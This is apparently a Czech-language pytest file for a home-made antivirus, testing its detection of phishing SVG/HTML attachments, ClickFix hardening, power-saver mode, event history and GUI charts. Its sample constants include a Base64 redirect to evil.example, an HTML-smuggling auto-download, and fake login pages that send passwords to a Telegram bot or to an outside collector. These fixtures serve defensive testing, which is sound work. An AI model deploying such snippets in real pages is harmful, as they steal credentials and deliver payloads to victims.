"""Testy verze 1.9: podvodné přílohy SVG/HTML, zpevnění proti ClickFix, šetrný režim, historie událostí
a graf v Přehledu."""

from __future__ import annotations

import csv
import sys
import time

import pytest

from antivir import history, phishing, power, security_check
from antivir.config import Settings

win = pytest.mark.skipif(sys.platform != "win32", reason="jen ve Windows")

# --------------------------------------------------------------- vzorky
SVG_ICON = b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" width="24" height="24">' \
           b'<path d="M12 2L2 22h20z" fill="#c00"/></svg>'
SVG_ANIMATED = b'<svg xmlns="http://www.w3.org/2000/svg"><circle r="5" onload="this.setAttribute(\'r\', 6)"/></svg>'
SVG_REDIRECT = (b'<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA['
                b'var u = atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGUvbG9naW4="); window.location.href = u + "#obet@firma.cz";'
                b']]></script></svg>')
SVG_FORM = (b'<svg xmlns="http://www.w3.org/2000/svg"><foreignObject width="400" height="300">'
            b'<body xmlns="http://www.w3.org/1999/xhtml"><form><input type="password"/></form></body>'
            b'</foreignObject></svg>')
HTML_SMUGGLING = (b'<!DOCTYPE html><html><body><script>var d = atob("UEsDBA..."); var b = new Blob([d]);'
                  b'var a = document.createElement("a"); a.href = URL.createObjectURL(b); a.download = "faktura.zip";'
                  b'a.click();</script></body></html>')
HTML_TELEGRAM = (b'<html><head><title>Microsoft 365 - P\xc5\x99ihl\xc3\xa1\xc5\xa1en\xc3\xad</title></head><body>'
                 b'<form id="f"><input type="email"><input type="password" name="p"></form><script>'
                 b'fetch("https://api.telegram.org/bot123:ABC/sendMessage?chat_id=1&text=" + p.value)</script>'
                 b'</body></html>')
HTML_LOGIN_OBFUSCATED = (b'<html><head><title>OneDrive</title></head><body>'
                         b'<form action="https://sber-dat.example/p.php" method="post"><input type="password"></form>'
                         b'<script>eval(atob("ZG9jdW1lbnQud3JpdGUoMSk="));</script></body></html>')
HTML_BENIGN = (b'<!DOCTYPE html><html><head><title>Moje str\xc3\xa1nka</title>'
               b'<script>if (!window.fetch) { window.location.href = "/old.html"; }</script></head>'
               b'<body><form action="/hledat"><input type="text" name="q"></form></body></html>')


def test_svg_detection():
    assert phishing.check_phishing("ikona.svg", SVG_ICON) == []
    assert phishing.check_phishing("anim.svg", SVG_ANIMATED) == []
    f = phishing.check_phishing("Hlasova_zprava.svg", SVG_REDIRECT)
    assert len(f) == 1 and f[0].severity == "suspicious" and f[0].engine == "phishing"
    assert "přesměruje" in f[0].name and "Base64" in f[0].name
    assert "formulář" in phishing.check_phishing("x.svg", SVG_FORM)[0].name


def test_html_detection():
    assert "HTML smuggling" in phishing.check_phishing("faktura.html", HTML_SMUGGLING)[0].name
    tg = phishing.check_phishing("login.htm", HTML_TELEGRAM)[0].name
    assert "Telegram" in tg and "heslo" in tg
    obf = phishing.check_phishing("onedrive.html", HTML_LOGIN_OBFUSCATED)[0].name
    assert "heslo" in obf and "OneDrive" in obf
    assert phishing.check_phishing("web.html", HTML_BENIGN) == []
    # uložená stránka (Ctrl+S) s přihlášením se nehlásí, jednoznačné znaky ano
    saved = b"<!-- saved from url=(0024)https://login.example/ -->\n" + HTML_LOGIN_OBFUSCATED
    assert phishing.check_phishing("ulozena.html", saved) == []
    assert phishing.check_phishing("ulozena.html", b"<!-- saved from url=(0010)x -->" + HTML_SMUGGLING)
    # velké stránky jen podle jednoznačných znaků
    big = HTML_LOGIN_OBFUSCATED + b"<!--" + b"x" * phishing.SMALL_HTML + b"-->"
    assert phishing.check_phishing("velka.html", big) == []


def test_kind_sniffing():
    # příloha s nevinnou příponou se pozná podle obsahu
    assert phishing.kind_of("zprava.txt", SVG_REDIRECT) == "svg"
    assert phishing.kind_of("zprava.txt", HTML_SMUGGLING) == "html"
    assert phishing.kind_of("poznamky.txt", b"obycejny text <svg>") is None
    assert phishing.kind_of("foto.jpg", SVG_REDIRECT) is None
    assert phishing.check_phishing("Voicemail.txt", SVG_REDIRECT)
    utf16 = SVG_REDIRECT.decode().encode("utf-16")
    assert phishing.check_phishing("x.svg", utf16)


def test_scanner_reports_phishing(tmp_path, monkeypatch):
    monkeypatch.setenv("ANTIVIR_HOME", str(tmp_path / "home"))
    from antivir.engine import Engine

    eng = Engine(Settings(tmp_path / "home" / "settings.json"))
    f = tmp_path / "Zmeskany_hovor.svg"
    f.write_bytes(SVG_REDIRECT)
    r = eng.scanner.scan_file(str(f))
    assert r.verdict == "suspicious" and r.description.startswith("phishing: Podvodný obrázek SVG")
    ok = tmp_path / "logo.svg"
    ok.write_bytes(SVG_ICON)
    assert eng.scanner.scan_file(str(ok)).verdict == "clean"
    # i uvnitř archivu ZIP
    import io
    import zipfile

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("faktura.html", HTML_SMUGGLING)
    zf = tmp_path / "priloha.zip"
    zf.write_bytes(buf.getvalue())
    r = eng.scanner.scan_file(str(zf))
    assert r.verdict == "suspicious" and "v archivu: faktura.html" in r.description


def test_explain_phishing():
    from antivir.explain import LIKELY, explain

    e = explain("phishing: Podvodný obrázek SVG: skript v obrázku automaticky přesměruje na jinou stránku")
    assert e.certainty == LIKELY and "heslo" in e.reasons[0]
    assert "soubor znáte" in explain("phishing: X", in_quarantine=True).advice


# --------------------------------------------------------------- zpevnění
def test_runs_detection():
    from antivir import hardening

    assert hardening.runs(r'"%SystemRoot%\System32\WScript.exe" "%1" %*')
    assert hardening.runs(r'C:\Windows\SysWOW64\mshta.exe "%1" {1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}%U{1E460BD7}')
    assert not hardening.runs(hardening.NOTEPAD)
    assert not hardening.runs(r'"C:\Program Files\Microsoft VS Code\Code.exe" "%1"')
    assert not hardening.runs(None)
    assert hardening.scripts_protected({}) is None
    assert hardening.scripts_protected({".js": False, ".hta": False}) is True
    assert hardening.scripts_protected({".js": True, ".hta": False}) is False


def test_security_check_scripts():
    checks = {c.id: c for c in security_check.evaluate({"scripts": {".hta": True, ".js": True, ".vbs": False}})}
    c = checks["scripts"]
    assert c.status == security_check.WARN and ".hta, .js" in c.detail and c.fix_label
    ok = {c.id: c for c in security_check.evaluate({"scripts": {".hta": False, ".js": False}})}
    assert ok["scripts"].status == security_check.OK and not ok["scripts"].fix_label
    assert "scripts" not in {c.id for c in security_check.evaluate({"scripts": None})}


@win
def test_protect_and_restore_scripts():
    from antivir import hardening

    before = hardening.script_status()
    assert set(before) == set(hardening.SCRIPT_TYPES)
    try:
        hardening.protect_scripts()
        after = hardening.script_status()
        assert not any(after.values()), after
        assert hardening.scripts_protected() is True
        assert security_check.fix("scripts") is True
    finally:
        hardening.unprotect_scripts()
    assert hardening.script_status() == before


@win
def test_run_dialog_toggle():
    from antivir import hardening

    was = hardening.run_dialog_disabled()
    try:
        hardening.set_run_dialog_disabled(True)
        assert hardening.run_dialog_disabled()
        hardening.set_run_dialog_disabled(False)
        assert not hardening.run_dialog_disabled()
    finally:
        hardening.set_run_dialog_disabled(was)


# --------------------------------------------------------------- šetrný režim
def test_power_saver(tmp_path):
    s = Settings(tmp_path / "s.json")
    assert s.get("power_saver") is True
    assert power.scan_wait_reason(s, 0, battery=True, idle=999) == "počítač běží na baterii"
    assert power.scan_wait_reason(s, power.MAX_BATTERY_WAIT + 1, battery=True, idle=999) is None
    assert power.scan_wait_reason(s, 60, battery=False, idle=10) == "počítač se právě používá"
    assert power.scan_wait_reason(s, power.MAX_IDLE_WAIT + 1, battery=False, idle=10) is None
    assert power.scan_wait_reason(s, 60, battery=False, idle=power.IDLE_SECONDS) is None
    assert power.scan_wait_reason(s, 60, battery=False, idle=None) is None  # nečinnost nelze zjistit
    assert power.heavy_task_blocked(s, battery=True) == "počítač běží na baterii"
    assert power.heavy_task_blocked(s, battery=False) is None
    s.set("power_saver", False)
    assert power.scan_wait_reason(s, 0, battery=True, idle=0) is None
    assert power.heavy_task_blocked(s, battery=True) is None
    assert isinstance(power.on_battery(), bool)


@win
def test_idle_seconds_windows():
    idle = power.idle_seconds()
    assert idle is not None and idle >= 0


# --------------------------------------------------------------- historie
def _history(tmp_path):
    h = history.EventHistory(tmp_path / "events.jsonl")
    now = time.time()
    h.add("malware", "Souborový štít", "Win.Trojan; karanténa", "C:\\a.exe", "Karanténa", when=now - 3600)
    h.add("suspicious", "Hlídač systému", "Nový program po spuštění", "Updater", "Upozornění", when=now - 3 * 86400)
    h.add("info", "Aktualizace aplikací", "Aktualizováno 3 z 3 aplikací", when=now - 40 * 86400)
    return h, now


def test_filter_events(tmp_path):
    h, now = _history(tmp_path)
    ev = h.recent(100)
    assert len(history.filter_events(ev)) == 3
    assert [e.level for e in history.filter_events(ev, "threats")] == ["malware"]
    assert [e.level for e in history.filter_events(ev, "warnings")] == ["suspicious"]
    assert [e.level for e in history.filter_events(ev, "info")] == ["info"]
    assert len(history.filter_events(ev, since=now - 7 * 86400)) == 2
    assert [e.source for e in history.filter_events(ev, query="trojan")] == ["Souborový štít"]
    assert [e.source for e in history.filter_events(ev, query="UPDATER")] == ["Hlídač systému"]


def test_export_csv(tmp_path):
    h, _ = _history(tmp_path)
    out = tmp_path / "udalosti.csv"
    assert history.export_csv(h.recent(100), out) == 3
    raw = out.read_bytes()
    assert raw.startswith(b"\xef\xbb\xbf")  # Excel pozná UTF-8
    rows = list(csv.reader(out.read_text(encoding="utf-8-sig").splitlines(), delimiter=";"))
    assert rows[0][:3] == ["Čas", "Závažnost", "Zdroj"]
    assert rows[1][1] == "Hrozba" and rows[1][5] == "Win.Trojan; karanténa" and rows[3][1] == "Informace"


def test_daily_counts(tmp_path):
    h, now = _history(tmp_path)
    days = history.daily_counts(h.recent(100), 30, now=now)
    assert len(days) == 30
    assert sum(t for _, t, _ in days) == 1 and sum(w for _, _, w in days) == 1  # 40 dní stará se nepočítá
    import datetime as dt

    today = dt.date.fromtimestamp(now)
    assert days[-1][0] == f"{today.day}.{today.month}."


# --------------------------------------------------------------- rozhraní
def test_plural_and_score_tip():
    pytest.importorskip("tkinter")
    from antivir.gui.pages_main import plural, score_tip

    assert plural(1, "hrozba", "hrozby", "hrozeb") == "1 hrozba"
    assert plural(3, "hrozba", "hrozby", "hrozeb") == "3 hrozby"
    assert plural(5, "hrozba", "hrozby", "hrozeb") == "5 hrozeb"
    assert plural(0, "hrozba", "hrozby", "hrozeb") == "0 hrozeb"
    assert score_tip("Skóre zabezpečení: 80/100 – nejvíc pomůže: UAC (+25)") == "Nejvíc pomůže: UAC (+25)"
    assert score_tip("Skóre zabezpečení: 100/100 – výborně, vše je v pořádku.") == "Výborně, vše je v pořádku."


def _tk_root():
    tk = pytest.importorskip("tkinter")
    try:
        root = tk.Tk()
    except tk.TclError:
        pytest.skip("bez displeje")
    root.withdraw()
    return root


def test_ring_chart_and_scroll_area():
    root = _tk_root()
    try:
        import tkinter as tk

        from antivir.gui import common

        c = tk.Canvas(root, width=80, height=80)
        common.draw_score_ring(c, 72, 80, common.GREEN)
        texts = [c.itemcget(i, "text") for i in c.find_all() if c.type(i) == "text"]
        assert texts == ["72"] and any(c.type(i) == "arc" for i in c.find_all())
        common.draw_score_ring(c, None, 80, common.GRAY)
        assert [c.itemcget(i, "text") for i in c.find_all() if c.type(i) == "text"] == ["?"]

        days = [(f"{d}.12.", d % 3 == 0, d % 4 == 0) for d in range(1, 31)]
        days = [(d, int(t), int(w)) for d, t, w in days]
        ch = tk.Canvas(root, width=300, height=60)
        common.draw_activity_chart(ch, days, 300, 60)
        rects = [i for i in ch.find_all() if ch.type(i) == "rectangle"]
        reds = [i for i in rects if ch.itemcget(i, "fill") == common.RED]
        assert len(reds) == sum(t for _, t, _ in days)
        assert all(0 <= ch.coords(i)[0] and ch.coords(i)[2] <= 300.5 for i in rects)

        area = common.ScrollArea(root)
        area.pack(fill="both", expand=True)
        root.geometry("300x200")
        for i in range(40):
            tk.Label(area.body, text=f"řádek {i}").pack()
        root.deiconify()
        root.update()
        assert area.needs_scroll() and area.bar.winfo_ismapped()
        for w in list(area.body.winfo_children())[3:]:
            w.destroy()
        root.update()
        assert not area.needs_scroll() and not area.bar.winfo_ismapped()
    finally:
        root.destroy()


def test_html_false_positives_and_data_links():
    export = (b"<html><body><button onclick='save()'>Export CSV</button><script>function save(){"
              b"var b = new Blob([rows.join('\\n')]); var a = document.createElement('a');"
              b"a.href = URL.createObjectURL(b); a.download = 'data.csv'; a.click();}</script></body></html>")
    assert phishing.check_phishing("report.html", export) == []
    font = (b"<html><head><style>@font-face{src:url(data:application/octet-stream;base64,"
            + b"AAAA" * 2000 + b")}</style></head><body>Zpr\xc3\xa1va</body></html>")
    assert phishing.check_phishing("zprava.html", font) == []
    # velká stránka s knihovnou grafů (umí stáhnout obrázek) bez vloženého souboru
    chart = (b"<html><script>" + b"var x=1;" * (phishing.SMALL_HTML // 8 + 10)
             + b"var b=new Blob([new Uint8Array(atob(s))]);u=URL.createObjectURL(b);a.download='graf.png'</script></html>")
    assert phishing.check_phishing("graf.html", chart) == []
    # tatáž velká stránka s vloženým zakódovaným programem se hlásí
    payload = chart.replace(b"<script>", b"<script>var s='" + b"TVqQ" * 20000 + b"';", 1)
    assert "smuggling" in phishing.check_phishing("graf.html", payload)[0].name
    link = b'<html><body><a href="data:application/zip;base64,UEsDBBQ=" download="faktura.zip">St\xc3\xa1hnout</a></body></html>'
    assert "smuggling" in phishing.check_phishing("faktura.html", link)[0].name
    assert phishing.check_phishing("x.html", link.replace(b' download="faktura.zip"', b"")) == []


def test_phishing_check_is_fast():
    data = (b"<html><script>" + b"var a = 'abc' + 'def'; document.title = a;\n" * 100000)[:phishing.MAX_BYTES]
    start = time.perf_counter()
    phishing.check_phishing("velka.html", data)
    phishing.check_phishing("velka.svg", b"<svg><script>" + data)
    assert time.perf_counter() - start < 1.0
